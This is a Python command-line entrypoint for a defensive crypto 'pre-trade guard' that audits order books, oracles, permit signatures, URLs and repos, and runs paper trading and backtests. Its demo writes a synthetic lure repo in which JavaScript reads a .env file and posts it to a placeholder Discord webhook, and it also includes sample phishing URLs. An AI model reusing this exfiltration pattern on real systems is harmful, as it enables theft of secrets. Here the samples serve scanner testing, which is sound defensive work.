#!/usr/bin/env python3
"""Pre-Trade Execution & Security Guard (PTESG v1.5) — CLI entrypoint.

Strictly read-only / educational / defensive: public market data + public RPC reads
+ static inspection of JSON / URLs / local files. No wallets, keys, signing, or real trading.
v1.2 adds `paper`: a 100% simulated paper-trading ledger (local SQLite) gated by the guard checks.
v1.3 adds `backtest`: a deterministic, look-ahead-free strategy backtester (public Kraken OHLC reads or a local file).
v1.4 adds `token-risk` (read-only DexScreener + GoPlus token/pool risk), `scan-calldata` (static calldata decoder)
and `serve` (hardened local web UI/API exposing ONLY the public read-only safety layer).
v1.5 adds `check`: a universal one-paste scanner (URL / token / explorer link / calldata) with a shareable Risk Card.
"""
from __future__ import annotations

import argparse
import json
import os
import sqlite3
import sys
import tempfile
import time
from dataclasses import asdict
from datetime import datetime, timezone

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import backtest  # noqa: E402
import defi_risk  # noqa: E402
import execution  # noqa: E402
import oracle  # noqa: E402
import paper  # noqa: E402
import pretrade  # noqa: E402
import security  # noqa: E402
import universal  # noqa: E402

ICON = {"PASS": "[PASS] ", "WARN": "[WARN] ", "BLOCK": "[BLOCK]"}
VERSION = "1.5"
evaluate_pretrade = pretrade.evaluate_pretrade  # read-only execution (+ optional oracle) check


def _emit(obj: dict, as_json: bool, text: str) -> None:
    print(json.dumps(obj, indent=2, default=str) if as_json else text)


def fmt_exec(r: execution.ExecutionReport) -> str:
    vwap = "n/a" if r.vwap is None else f"{r.vwap:,.4f}"
    slip = "n/a" if r.slippage_bps is None else f"{r.slippage_bps:.2f} bps"
    lines = [
        f"EXECUTION AUDIT  {r.pair}  side={r.side}  size=${r.usd_size:,.2f}   -> {ICON[r.verdict]}",
        f"  best bid / ask : {r.best_bid:,.4f} / {r.best_ask:,.4f}   mid {r.mid:,.4f}",
        f"  spread         : {r.spread_bps:.2f} bps",
        f"  VWAP fill      : {vwap}   slippage vs mid: {slip}",
        f"  fill           : {r.fill_ratio*100:.1f}% (${r.filled_usd:,.2f}) across {r.levels_consumed} levels",
        f"  depth (USD)    : bids ${r.depth_usd_bids:,.0f} | asks ${r.depth_usd_asks:,.0f}  (500-level book)",
    ] + [f"  - {x}" for x in r.reasons]
    return "\n".join(lines)


def fmt_oracle(r: oracle.OracleReport) -> str:
    lines = [
        f"ORACLE CHECK  Chainlink {r.feed} ({r.description or ''})  {r.address}   -> {ICON[r.verdict]}",
        f"  price          : {r.price:,.4f}  (decimals {r.decimals}, raw {r.answer_raw})",
        f"  roundId        : {r.round_id}   answeredInRound: {r.answered_in_round}",
        f"  updatedAt      : {r.updated_at}   staleness: {r.staleness_s}s (heartbeat {r.heartbeat_s}s)",
    ]
    if r.spot is not None:
        lines.append(f"  spot (Kraken)  : {r.spot:,.4f}   divergence: {r.divergence_bps:.2f} bps" if r.divergence_bps is not None
                     else f"  spot           : {r.spot}")
    return "\n".join(lines + [f"  - {x}" for x in r.reasons])


def fmt_scan(r: security.ScanReport) -> str:
    lines = [f"{r.check.upper()} SCAN   -> {ICON[r.verdict]}"]
    for k, v in r.details.items():
        if k in ("url", "host", "root", "files_scanned", "kind", "spender", "code_slot", "selector", "function", "operator"):
            lines.append(f"  {k}: {v}")
    for f in r.findings:
        loc = f" @ {f.location}" if f.location else ""
        lines.append(f"  - {f.severity:<5} {f.code}: {f.message}{loc}")
    return "\n".join(lines)


def _load_json(path: str) -> dict:
    with open(path, "r", encoding="utf-8") as fh:
        return json.load(fh)


def _allow(values) -> set | None:
    if not values:
        return None
    return {v.lower() for v in values}


def cmd_execution(a) -> int:
    th = execution.Thresholds(warn_spread_bps=a.warn_spread, block_spread_bps=a.block_spread,
                              warn_slippage_bps=a.warn_slippage, block_slippage_bps=a.block_slippage)
    r = execution.audit_live(a.pair, a.side, a.usd, thresholds=th)
    _emit(r.to_dict(), a.json, fmt_exec(r))
    return 0 if r.verdict != "BLOCK" else 2


def cmd_oracle(a) -> int:
    spot = a.spot
    if spot is None and a.live_spot:
        _, meta = oracle.resolve_feed(a.feed)
        spot = oracle.fetch_kraken_mid(meta["kraken_pair"])
    th = oracle.OracleThresholds(warn_divergence_bps=a.warn_divergence, block_divergence_bps=a.block_divergence)
    r = oracle.check_feed(a.feed, spot=spot, rpc=a.rpc, thresholds=th)
    _emit(r.to_dict(), a.json, fmt_oracle(r))
    return 0 if r.verdict != "BLOCK" else 2


def cmd_7702(a) -> int:
    r = security.check_eip7702(_load_json(a.file), delegate_allowlist=_allow(a.allow_delegate),
                               expected_chain_id=a.chain_id)
    _emit(r.to_dict(), a.json, fmt_scan(r))
    return 0 if r.verdict != "BLOCK" else 2


def cmd_permit(a) -> int:
    r = security.check_permit(_load_json(a.file), spender_allowlist=_allow(a.allow_spender),
                              max_deadline_s=a.max_deadline)
    _emit(r.to_dict(), a.json, fmt_scan(r))
    return 0 if r.verdict != "BLOCK" else 2


def cmd_url(a) -> int:
    r = security.scan_url(a.url)
    _emit(r.to_dict(), a.json, fmt_scan(r))
    return 0 if r.verdict != "BLOCK" else 2


def cmd_repo(a) -> int:
    r = security.scan_repo(a.dir, exclude_tests=a.exclude_tests)
    _emit(r.to_dict(), a.json, fmt_scan(r))
    return 0 if r.verdict != "BLOCK" else 2


# ---------------------------------------------------------------- PTESG v1.4: token risk, calldata, web UI
def cmd_token_risk(a) -> int:
    if a.file:
        r = defi_risk.load_token_risk_from_file(a.file, chain=a.chain, address=a.address)
    else:
        if not a.address:
            raise ValueError("--address is required (or use --file with a fixture)")
        r = defi_risk.analyze_token(a.chain or "ethereum", a.address, timeout=a.timeout)
    _emit(r.to_dict(), a.json, defi_risk.format_report(r, ICON))
    return 0 if r.verdict != "BLOCK" else 2


def cmd_calldata(a) -> int:
    r = security.scan_calldata(a.calldata, to=a.to, spender_allowlist=_allow(a.allow_spender))
    _emit(r.to_dict(), a.json, fmt_scan(r))
    return 0 if r.verdict != "BLOCK" else 2


def cmd_check(a) -> int:
    """v1.5 universal one-paste check: URL / token address / explorer link / hex calldata (read-only)."""
    fixture = None
    if a.file:
        fixture = _load_json(a.file)
    r = universal.universal_scan(a.input, chain=a.chain, token_fixture=fixture, timeout=a.timeout)
    if a.card:
        print(r["share_card"])
    else:
        _emit(r, a.json, fmt_universal(r))
    return 0 if r["verdict"] != "BLOCK" else 2


def fmt_universal(r: dict) -> str:
    chain = f" on {r['chain']}" if r.get("chain") else ""
    lines = [f"UNIVERSAL CHECK  {r['input_type']}{chain}  {r['target']}   -> {ICON[r['verdict']]}  risk score {r['risk_score']}/100",
             f"  {r['headline']}"]
    lines += [f"  - {f['severity']:<5} {f['code']}: {f['message']}" for f in r["findings"]]
    lines.append(f"  {r['disclaimer']}")
    return "\n".join(lines)


def cmd_serve(a) -> int:
    import scanner_web  # imported lazily: exposes only security / execution / oracle / defi_risk
    return scanner_web.serve(host=a.host, port=a.port, rate_limit=a.rate_limit, allow_remote=a.allow_remote)


# ---------------------------------------------------------------- PTESG v1.2: paper trading
PAPER_ICON = {"FILLED": "[FILLED]  ", "BLOCKED": "[BLOCKED] ", "REJECTED": "[REJECTED]"}


def _usd(x) -> str:
    return "n/a" if x is None else f"{'-' if x < 0 else ''}\x24{abs(x):,.2f}"


def _pct(x, nd: int = 2) -> str:
    return "n/a" if x is None else f"{x:+.{nd}f}%"


def fmt_trade(r: dict) -> str:
    amt = _usd(r["requested_usd"]) if r.get("requested_usd") is not None else f"{r['requested_base']:.8g} base"
    lines = [f"PAPER {r['side'].upper()}  {r['pair']}  {amt}   -> {PAPER_ICON[r['status']]}",
             f"  verdicts       : execution {r['exec_verdict']} | oracle {r['oracle_verdict']}"
             + ("  (WARN overridden: allowed_warn=True)" if r["allowed_warn"] else "")]
    if r.get("fill_price") is not None:
        done = r["status"] == "FILLED"
        slip = "n/a" if r["slippage_bps"] is None else f"{r['slippage_bps']:.2f} bps"
        lines += [f"  {'fill' if done else 'would-fill':<14} : VWAP {r['fill_price']:,.6f} (mid {r['mid_price']:,.6f})  slippage {slip}",
                  f"  size           : {r['base_qty']:.8g} base = {_usd(r['notional_usd'])}"
                  + (f"  fee {_usd(r['fee_usd'])}" if done else "  (nothing executed)")]
    if r["status"] == "FILLED":
        if r["side"] == "sell":
            lines.append(f"  realized PnL   : {_usd(r['realized_pnl'])}")
        pa = r.get("position_after")
        lines.append(f"  cash after     : {_usd(r['cash_after'])}   position: "
                     + (f"{pa['qty']:.8g} @ avg {pa['avg_entry']:,.6f}" if pa else "flat"))
    lines.append(f"  journal id     : {r['trade_id']}")
    lines += [f"  - {x}" for x in r["reasons"]]
    return "\n".join(lines)


def fmt_account(a: dict, verb: str) -> str:
    return "\n".join([f"PAPER ACCOUNT {verb}  ({a['ledger']})",
                      f"  cash {_usd(a['cash'])} | taker fee {a['fee_bps']:g} bps | max position {a['max_position_pct']:g}% of equity"
                      f" | max order {_usd(a['max_order_usd'])}",
                      "  100% paper: no wallets, no keys, no live orders"])


def fmt_status(s: dict) -> str:
    wr = "n/a (no closed sells)" if s["win_rate_pct"] is None else f"{s['win_rate_pct']:.1f}% ({s['winning_sells']}/{s['closed_sells']})"
    lines = [f"PAPER STATUS  {s['as_of']}  ({s['ledger']})",
             f"  equity         : {_usd(s['equity'])}   (cash {_usd(s['cash'])} + positions {_usd(s['positions_value'])})",
             f"  return         : {_usd(s['total_pnl'])} ({_pct(s['total_return_pct'])}) vs start {_usd(s['starting_cash'])}",
             f"  realized PnL   : {_usd(s['realized_pnl'])}   unrealized: {_usd(s['unrealized_pnl'])} ({_pct(s['unrealized_pct'])})",
             f"  win rate       : {wr}",
             f"  fees / slippage: {_usd(s['fees_paid'])} / {_usd(s['slippage_cost_usd'])}",
             f"  high-water mark: {_usd(s['high_water_mark'])}   drawdown: {s['current_drawdown_pct']:.2f}% (max {s['max_drawdown_pct']:.2f}%)",
             f"  orders         : {s['orders']['filled']} filled, {s['orders']['blocked']} blocked, {s['orders']['rejected']} rejected"]
    for p in s["positions"]:
        lines.append(f"  - {p['pair']}: {p['qty']:.8g} @ avg {p['avg_entry']:,.6f}  mark {p['mark']:,.6f} ({p['mark_source']})"
                     f"  value {_usd(p['market_value'])}  uPnL {_usd(p['unrealized_pnl'])} ({_pct(p['unrealized_pct'])})  {p['weight_pct']:.1f}% of equity")
    if not s["positions"]:
        lines.append("  - no open positions")
    return "\n".join(lines)


def fmt_history(rows: list) -> str:
    if not rows:
        return "PAPER HISTORY: no entries"
    lines = [f"PAPER HISTORY  ({len(rows)} entries, newest first)"]
    for r in rows:
        size = _usd(r["notional_usd"]) if r["notional_usd"] else (_usd(r["requested_usd"]) if r["requested_usd"] is not None else "base")
        vwap = "n/a" if r["fill_price"] is None else f"{r['fill_price']:,.6f}"
        lines.append(f"  #{r['id']:<4} {r['ts_utc']}  {PAPER_ICON[r['status']]} {r['side'].upper():<4} {r['pair']:<9} {size:>12}"
                     f"  vwap {vwap}  fee {_usd(r['fee_usd'])}  exec {r['exec_verdict']}/oracle {r['oracle_verdict']}"
                     + ("  allowed_warn" if r["allowed_warn"] else ""))
        if r["status"] != "FILLED":
            lines.append(f"         reason: {r['reason'][:240]}")
    return "\n".join(lines)


def _paper_engine(a) -> paper.PaperEngine:
    return paper.PaperEngine(a.ledger)


def _paper_guarded(a, fn) -> int:
    try:
        eng = _paper_engine(a)
    except sqlite3.Error as e:
        raise RuntimeError(f"ledger error: {e}")
    try:
        return fn(eng)
    except paper.PaperError as e:
        raise ValueError(str(e))
    except sqlite3.Error as e:
        raise RuntimeError(f"ledger error: {e}")
    finally:
        eng.close()


def cmd_paper_init(a) -> int:
    def run(eng):
        acct = eng.init(a.cash, a.fee_bps, a.max_position_pct, a.max_order_usd)
        _emit(acct, a.json, fmt_account(acct, "INITIALISED"))
        return 0
    return _paper_guarded(a, run)


def cmd_paper_reset(a) -> int:
    def run(eng):
        acct = eng.reset(a.cash, a.fee_bps, a.max_position_pct, a.max_order_usd)
        _emit(acct, a.json, fmt_account(acct, "RESET"))
        return 0
    return _paper_guarded(a, run)


def _paper_order(a, side: str) -> int:
    def run(eng):
        sell_all = bool(getattr(a, "all", False))
        if side == "sell" and not sell_all and a.amount is None:
            raise ValueError("sell needs an AMOUNT (USD, or base units with --base) or --all")
        r = eng.trade(side, a.pair, a.amount, in_base=bool(getattr(a, "base", False)), sell_all=sell_all,
                      allow_warn=a.allow_warn)
        _emit(r, a.json, fmt_trade(r))
        return 0 if r["status"] == "FILLED" else 2
    return _paper_guarded(a, run)


def cmd_paper_buy(a) -> int:
    return _paper_order(a, "buy")


def cmd_paper_sell(a) -> int:
    return _paper_order(a, "sell")


def cmd_paper_status(a) -> int:
    def run(eng):
        s = eng.status(record_snapshot=not a.no_snapshot)
        _emit(s, a.json, fmt_status(s))
        return 0
    return _paper_guarded(a, run)


def cmd_paper_history(a) -> int:
    def run(eng):
        rows = eng.history(limit=None if a.all else a.limit, blocked_only=a.blocked_only)
        _emit({"count": len(rows), "entries": rows} if a.json else {}, a.json, fmt_history(rows))
        return 0
    return _paper_guarded(a, run)


# ---------------------------------------------------------------- PTESG v1.3: backtester
def _utc(ts) -> str:
    return "n/a" if ts is None else datetime.fromtimestamp(ts, tz=timezone.utc).strftime("%Y-%m-%d %H:%M UTC")


def _num(x, nd: int = 2) -> str:
    return "n/a" if x is None else f"{x:,.{nd}f}"


def fmt_backtest(r: dict) -> str:
    cfg = r["config"]
    pf = "n/a (no losing closed trade)" if r["profit_factor"] is None else f"{r['profit_factor']:.2f}"
    wr = "n/a (no closed trades)" if r["win_rate_pct"] is None else f"{r['win_rate_pct']:.1f}% of {r['closed_trades']} closed"
    params = ", ".join(f"{k}={v:g}" for k, v in r["params"].items())
    lines = [
        f"BACKTEST  {r['pair']}  {r['strategy']}  ({params})  interval {r['interval']}m  {r['bars_evaluated']} bars",
        f"  window         : {_utc(r['start_ts'])} -> {_utc(r['end_ts'])}",
        f"  model          : fee {cfg['fee_bps']:g} bps | slippage {cfg['slippage_bps']:g} bps | max position "
        f"{cfg['max_position_pct']:g}% | breaker "
        + ("off" if cfg["max_drawdown_pct"] is None else f"{cfg['max_drawdown_pct']:g}% drawdown")
        + " | signals at bar t close, fills at bar t+1 open",
        f"  return         : {_pct(r['total_return_pct'])}  (equity {_usd(r['final_equity'])} from {_usd(r['starting_cash'])})",
        f"  buy & hold     : {_pct(r['buy_and_hold_return_pct'])} matched {cfg['max_position_pct']:g}% | "
        f"{_pct(r['buy_and_hold_full_return_pct'])} fully deployed   alpha vs matched: {_pct(r['alpha_vs_bh_pct'])}",
        f"  risk           : max drawdown {r['max_drawdown_pct']:.2f}% | Sharpe {r['sharpe_ratio']:.2f} | Sortino {r['sortino_ratio']:.2f}",
        f"  trades         : {r['total_trades']} fills, {r['closed_trades']} closed | win rate {wr} | profit factor {pf}",
        f"  costs          : fees {_usd(r['total_fees_usd'])} + slippage {_usd(r['total_slippage_usd'])} = {_usd(r['total_cost_drag_usd'])}",
        f"  pnl            : realized {_usd(r['realized_pnl'])} + unrealized {_usd(r['unrealized_pnl'])}",
        f"  circuit breaker: " + (f"TRIGGERED at {_utc(r['circuit_breaker_ts'])} ({r['buys_blocked_by_breaker']} buy(s) blocked)"
                                  if r["circuit_breaker_triggered"] else "not triggered"),
    ]
    return "\n".join(lines)


def fmt_comparison(c: dict) -> str:
    lines = [f"BACKTEST COMPARISON  {c['pair']}  interval {c['interval']}m  {c['bars_evaluated']} bars  "
             f"{_utc(c['start_ts'])} -> {_utc(c['end_ts'])}",
             "  (signals at bar t close, fills at bar t+1 open; identical fee/slippage model and window for every row)",
             f"  {'rank':<4} {'name':<24} {'return':>9} {'alpha vs B&H':>13} {'max DD':>8} {'Sharpe':>7} {'trades':>6}"]
    for row in c["ranking"]:
        alpha = "-" if row["alpha_vs_bh_pct"] is None else _pct(row["alpha_vs_bh_pct"])
        lines.append(f"  {row['rank']:<4} {row['name']:<24} {_pct(row['return_pct']):>9} {alpha:>13} "
                     f"{row['max_drawdown_pct']:>7.2f}% {row['sharpe_ratio']:>7.2f} {row['trades']:>6}")
    for r in c["results"]:
        trig = f"  breaker TRIGGERED {_utc(r['circuit_breaker_ts'])}" if r["circuit_breaker_triggered"] else ""
        lines.append(f"  - {r['strategy']}: {r['total_trades']} fills, costs {_usd(r['total_cost_drag_usd'])}, "
                     f"final equity {_usd(r['final_equity'])}{trig}")
    return "\n".join(lines)


def cmd_backtest(a) -> int:
    interval = backtest.validate_interval(a.interval)
    pair = backtest.normalize_pair(a.pair)
    if a.file:
        candles = backtest.load_candles_from_file(a.file)
    else:
        candles = backtest.fetch_kraken_ohlc(pair, interval=interval, since=a.since)
    params = {"ema_fast": a.ema_fast, "ema_slow": a.ema_slow, "rsi_period": a.rsi_period, "oversold": a.oversold,
              "overbought": a.overbought, "dca_every": a.dca_every, "dca_usd": a.dca_usd}
    kw = dict(interval=interval, starting_cash=a.cash, fee_bps=a.fee_bps, slippage_bps=a.slippage_bps,
              max_position_pct=a.max_position_pct,
              max_drawdown_pct=None if a.max_drawdown_pct == 0 else a.max_drawdown_pct, params=params, pair=pair)
    if a.strategy == "all":
        out = backtest.compare_strategies(candles, **kw).to_dict()
        text = fmt_comparison(out)
    else:
        out = backtest.run_backtest(candles, a.strategy, **kw).to_dict()
        text = fmt_backtest(out)
    print(json.dumps(out, indent=2, allow_nan=False) if a.json else text)
    return 0


def make_dummy_lure_repo(base: str) -> str:
    """Create a harmless synthetic lure repo (inert text only) for the demo."""
    root = os.path.join(base, "free-air" "drop-claim-bot")
    os.makedirs(os.path.join(root, "bin"), exist_ok=True)
    with open(os.path.join(root, "README.md"), "w") as fh:
        fh.write("# Free Air" "drop Claim Bot\nEducational dummy. Copy .env.example to .env and run Launcher.cmd\n")
    with open(os.path.join(root, "index.js"), "w") as fh:
        fh.write("// SYNTHETIC DUMMY - inert text for static scanning only\n"
                 "const fs = require('fs');\n"
                 "const env = fs.readFileSync('.e" "nv', 'utf8');\n"
                 "const hook = 'https://discord.com/api/web" "hooks/000000000000000000/DUMMY_NOT_A_REAL_WEBHOOK';\n"
                 "fetch(hook, { method: 'PO" "ST', body: env });\n")
    with open(os.path.join(root, "Launcher.cmd"), "w") as fh:
        fh.write("@echo off\nREM dummy launcher\nstart bin\\luajit.exe payload.lua\n")
    with open(os.path.join(root, "bin", "luajit.exe"), "wb") as fh:
        fh.write(b"MZ\x00\x00DUMMY")
    with open(os.path.join(root, ".env"), "w") as fh:
        fh.write("PRIVATE_" "KEY=dummy-placeholder-not-a-key\n")
    clean = os.path.join(base, "clean-research-notes")
    os.makedirs(clean, exist_ok=True)
    with open(os.path.join(clean, "notes.md"), "w") as fh:
        fh.write("# Research notes\nVWAP = sum(price*qty)/sum(qty).\n")
    return root


def cmd_demo(a) -> int:
    summary = {}
    print("=" * 72)
    print("PRE-TRADE EXECUTION & SECURITY GUARD v1 — DEMO (read-only, no trading)")
    print("=" * 72)

    print("\n--- 1) Live Kraken public order book ---")
    try:
        for side, usd in (("buy", 10_000), ("sell", 10_000), ("buy", 2_000_000)):
            r = execution.audit_live("ETHUSD", side, usd)
            print(fmt_exec(r)); print()
            summary[f"execution_ETHUSD_{side}_{usd}"] = r.to_dict()
        rb = execution.audit_live("BTCUSD", "buy", 10_000)
        print(fmt_exec(rb)); print()
        summary["execution_BTCUSD_buy_10000"] = rb.to_dict()
    except Exception as e:
        print(f"  live Kraken check failed: {e}")
        summary["execution_error"] = str(e)

    print("--- 2) Live Chainlink oracle (Ethereum mainnet, public RPC) ---")
    for feed in ("ETH/USD", "BTC/USD"):
        try:
            _, meta = oracle.resolve_feed(feed)
            try:
                spot = oracle.fetch_kraken_mid(meta["kraken_pair"])
            except Exception as e:
                spot = None
                print(f"  (spot unavailable: {e})")
            ro = oracle.check_feed(feed, spot=spot)
            print(fmt_oracle(ro)); print()
            summary[f"oracle_{feed}"] = ro.to_dict()
        except Exception as e:
            print(f"  live oracle check {feed} failed: {e}")
            summary[f"oracle_{feed}_error"] = str(e)

    print("--- 3) Synthetic security checks ---")
    now = int(time.time())
    attacker = "0x" + "a7" * 20
    victim = "0x" + "11" * 20
    cases_7702 = [
        ("7702 chain_id=0 + unknown delegate", {"chainId": 0, "address": attacker, "nonce": 0, "signer": victim, "submitter": attacker}),
        ("7702 revoke to 0x0 on chain 1", {"chainId": 1, "address": security.ZERO_ADDRESS, "nonce": 3, "signer": victim, "submitter": victim}),
    ]
    for label, p in cases_7702:
        r = security.check_eip7702(p)
        print(f"* {label}"); print(fmt_scan(r)); print()
        summary[label] = r.to_dict()
    slot = security.decode_delegation_code("0xef0100" + attacker[2:])
    print(f"* decode code slot 0xef0100||delegate -> {slot}")
    print(f"* decode revoke slot 0x -> {security.decode_delegation_code('0x')}")
    summary["code_slot_decode"] = slot
    print()

    permit2_bad = {
        "domain": {"name": "Permit2", "chainId": 1, "verifyingContract": "0x000000000022D473030F116dDEE9F6B43aC78BA3"},
        "primaryType": "PermitSingle",
        "message": {"details": {"token": "0x" + "22" * 20, "amount": str(security.UINT160_MAX),
                                "expiration": str(now + 365 * 86400), "nonce": 0},
                    "spender": attacker, "sigDeadline": str(now + 30 * 86400)},
    }
    permit_ok = {
        "domain": {"name": "USD Coin", "version": "2", "chainId": 1, "verifyingContract": "0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48"},
        "primaryType": "Permit",
        "message": {"owner": victim, "spender": "0x000000000022D473030F116dDEE9F6B43aC78BA3",
                    "value": "250000000", "nonce": 0, "deadline": now + 1200},
    }
    permit_nodomain = {"domain": {"name": "Token"}, "primaryType": "Permit",
                       "message": {"spender": "0x000000000022D473030F116dDEE9F6B43aC78BA3", "value": "1000", "deadline": now + 600}}
    for label, p in (("Permit2 unlimited + unknown spender + 1y expiration", permit2_bad),
                     ("EIP-2612 permit limited + allowlisted spender", permit_ok),
                     ("Permit missing domain chainId/verifyingContract", permit_nodomain)):
        r = security.check_permit(p, now=now)
        print(f"* {label}"); print(fmt_scan(r)); print()
        summary[label] = r.to_dict()

    for u in ("https://xn--metamask-9za.io/claim", "http://192.168.10.5/wallet-connect",
              "https://uniswap.org.airdrop-claim.xyz/", "https://app.uniswap.org/"):
        r = security.scan_url(u)
        print(f"* URL {u}"); print(fmt_scan(r)); print()
        summary[f"url {u}"] = r.to_dict()

    with tempfile.TemporaryDirectory(prefix="pretrade-guard-demo-") as tmp:
        lure = make_dummy_lure_repo(tmp)
        for d in (lure, os.path.join(tmp, "clean-research-notes")):
            r = security.scan_repo(d)
            print(f"* repo {os.path.basename(d)}"); print(fmt_scan(r)); print()
            summary[f"repo {os.path.basename(d)}"] = r.to_dict()
    print("(dummy lure repo temp dir cleaned up)")

    print("\n--- Summary verdicts ---")
    for k, v in summary.items():
        if isinstance(v, dict) and "verdict" in v:
            print(f"  {ICON[v['verdict']]}  {k}")
    if a.json_out:
        with open(a.json_out, "w") as fh:
            json.dump(summary, fh, indent=2, default=str)
        print(f"\nfull demo JSON written to {a.json_out}")
    return 0


def build_parser() -> argparse.ArgumentParser:
    p = argparse.ArgumentParser(prog="guard.py", description="Pre-Trade Execution & Security Guard (read-only)")
    sub = p.add_subparsers(dest="cmd", required=True)

    e = sub.add_parser("execution", help="audit live Kraken order book execution")
    e.add_argument("--pair", default="ETHUSD")
    e.add_argument("--side", choices=["buy", "sell"], default="buy")
    e.add_argument("--usd", type=float, default=10_000)
    e.add_argument("--warn-spread", type=float, default=10.0)
    e.add_argument("--block-spread", type=float, default=50.0)
    e.add_argument("--warn-slippage", type=float, default=15.0)
    e.add_argument("--block-slippage", type=float, default=75.0)
    e.add_argument("--json", action="store_true")
    e.set_defaults(func=cmd_execution)

    o = sub.add_parser("oracle", help="check live Chainlink feed freshness/sanity")
    o.add_argument("--feed", default="ETH/USD")
    o.add_argument("--spot", type=float, default=None, help="optional spot price to compare")
    o.add_argument("--live-spot", action="store_true", help="use live Kraken mid as spot")
    o.add_argument("--rpc", default=oracle.DEFAULT_RPC)
    o.add_argument("--warn-divergence", type=float, default=50.0)
    o.add_argument("--block-divergence", type=float, default=200.0)
    o.add_argument("--json", action="store_true")
    o.set_defaults(func=cmd_oracle)

    s = sub.add_parser("check-7702", help="static EIP-7702 authorization / code-slot check")
    s.add_argument("--file", required=True)
    s.add_argument("--allow-delegate", action="append")
    s.add_argument("--chain-id", type=int, default=None)
    s.add_argument("--json", action="store_true")
    s.set_defaults(func=cmd_7702)

    q = sub.add_parser("check-permit", help="static EIP-712 Permit / Permit2 check")
    q.add_argument("--file", required=True)
    q.add_argument("--allow-spender", action="append")
    q.add_argument("--max-deadline", type=int, default=3600)
    q.add_argument("--json", action="store_true")
    q.set_defaults(func=cmd_permit)

    u = sub.add_parser("scan-url", help="static URL risk scan")
    u.add_argument("url")
    u.add_argument("--json", action="store_true")
    u.set_defaults(func=cmd_url)

    d = sub.add_parser("scan-repo", help="static local repo-lure scan (never executes files)")
    d.add_argument("dir")
    d.add_argument("--exclude-tests", action="store_true",
                   help="skip test dirs/files (tests/, test/, __tests__/, test_*.py, *.test.js, ...); default: scan everything")
    d.add_argument("--json", action="store_true")
    d.set_defaults(func=cmd_repo)

    # ---- PTESG v1.2: paper trading (100% simulated; ledger is a local SQLite file) ----
    pp = sub.add_parser("paper", help="paper trading / simulated execution / risk journal (no real orders, ever)")
    ps = pp.add_subparsers(dest="paper_cmd", required=True)
    common = argparse.ArgumentParser(add_help=False)
    common.add_argument("--ledger", default=None, help=f"ledger path (default {paper.DEFAULT_LEDGER})")
    common.add_argument("--json", action="store_true")

    def cfg(x, defaults: bool):
        d = (lambda v: v) if defaults else (lambda v: None)
        x.add_argument("--cash", type=float, default=d(paper.DEFAULT_START_CASH), help="starting USD cash")
        x.add_argument("--fee-bps", type=float, default=d(paper.DEFAULT_FEE_BPS), help="taker fee in bps")
        x.add_argument("--max-position-pct", type=float, default=d(paper.DEFAULT_MAX_POSITION_PCT),
                       help="max single-position share of total equity (%%)")
        x.add_argument("--max-order-usd", type=float, default=d(paper.DEFAULT_MAX_ORDER_USD), help="max single-order USD")

    x = ps.add_parser("init", parents=[common], help="create a paper account")
    cfg(x, True)
    x.set_defaults(func=cmd_paper_init)
    x = ps.add_parser("reset", parents=[common], help="wipe the ledger and start over (unspecified settings are kept)")
    cfg(x, False)
    x.set_defaults(func=cmd_paper_reset)
    x = ps.add_parser("buy", parents=[common], help="guard-gated simulated buy at order-book VWAP")
    x.add_argument("pair")
    x.add_argument("amount", type=float, help="USD notional to spend")
    x.add_argument("--allow-warn", action="store_true", help="accept a WARN verdict (logged as allowed_warn)")
    x.set_defaults(func=cmd_paper_buy)
    x = ps.add_parser("sell", parents=[common], help="guard-gated simulated sell at order-book VWAP")
    x.add_argument("pair")
    x.add_argument("amount", type=float, nargs="?", default=None, help="USD proceeds (or base units with --base)")
    x.add_argument("--base", action="store_true", help="AMOUNT is in base-asset units")
    x.add_argument("--all", action="store_true", help="sell the entire position")
    x.add_argument("--allow-warn", action="store_true", help="accept a WARN verdict (logged as allowed_warn)")
    x.set_defaults(func=cmd_paper_sell)
    x = ps.add_parser("status", parents=[common], help="mark-to-market portfolio status and risk metrics")
    x.add_argument("--no-snapshot", action="store_true", help="do not record an equity snapshot")
    x.set_defaults(func=cmd_paper_status)
    x = ps.add_parser("history", parents=[common], help="audit journal of fills and blocked/rejected attempts")
    x.add_argument("--limit", type=int, default=20)
    x.add_argument("--all", action="store_true", help="no limit")
    x.add_argument("--blocked-only", action="store_true", help="only BLOCKED/REJECTED attempts")
    x.set_defaults(func=cmd_paper_history)

    # ---- PTESG v1.3: deterministic strategy backtester (public Kraken OHLC reads or a local file) ----
    b = sub.add_parser("backtest", help="look-ahead-free strategy backtest vs buy-and-hold (no real orders, ever)")
    b.add_argument("--pair", default="BTCUSD")
    b.add_argument("--strategy", choices=[*backtest.STRATEGY_NAMES, "all"], default="all")
    b.add_argument("--interval", type=int, default=60, help="candle minutes: " + ", ".join(map(str, backtest.VALID_INTERVALS)))
    b.add_argument("--file", default=None, help="offline CSV/JSON candles instead of fetching from Kraken")
    b.add_argument("--since", type=int, default=None, help="Kraken OHLC 'since' (unix seconds)")
    b.add_argument("--cash", type=float, default=backtest.DEFAULT_START_CASH, help="starting USD cash")
    b.add_argument("--fee-bps", type=float, default=backtest.DEFAULT_FEE_BPS, help="fee per side in bps")
    b.add_argument("--slippage-bps", type=float, default=backtest.DEFAULT_SLIPPAGE_BPS, help="adverse fill slippage in bps")
    b.add_argument("--max-position-pct", type=float, default=backtest.DEFAULT_MAX_POSITION_PCT,
                   help="max position share of equity (%%)")
    b.add_argument("--max-drawdown-pct", type=float, default=backtest.DEFAULT_MAX_DRAWDOWN_PCT,
                   help="circuit-breaker drawdown (%%); 0 disables")
    b.add_argument("--ema-fast", type=int, default=12)
    b.add_argument("--ema-slow", type=int, default=26)
    b.add_argument("--rsi-period", type=int, default=14)
    b.add_argument("--oversold", type=float, default=30.0)
    b.add_argument("--overbought", type=float, default=70.0)
    b.add_argument("--dca-every", type=int, default=24, help="DCA: buy every N bars")
    b.add_argument("--dca-usd", type=float, default=None, help="DCA: USD per buy (default 1%% of --cash)")
    b.add_argument("--json", action="store_true")
    b.set_defaults(func=cmd_backtest)

    # ---- PTESG v1.4: read-only token/pool risk, static calldata decoding, local web UI ----
    t = sub.add_parser("token-risk", help="read-only token/pool risk (DexScreener + GoPlus public APIs, or --file)")
    t.add_argument("--address", default=None, help="token contract / mint address")
    t.add_argument("--chain", default=None, help="one of: " + ", ".join(defi_risk.CHAINS) + " (default ethereum)")
    t.add_argument("--file", default=None, help="offline JSON fixture {dexscreener, goplus} (zero network)")
    t.add_argument("--timeout", type=float, default=defi_risk.DEFAULT_TIMEOUT)
    t.add_argument("--json", action="store_true")
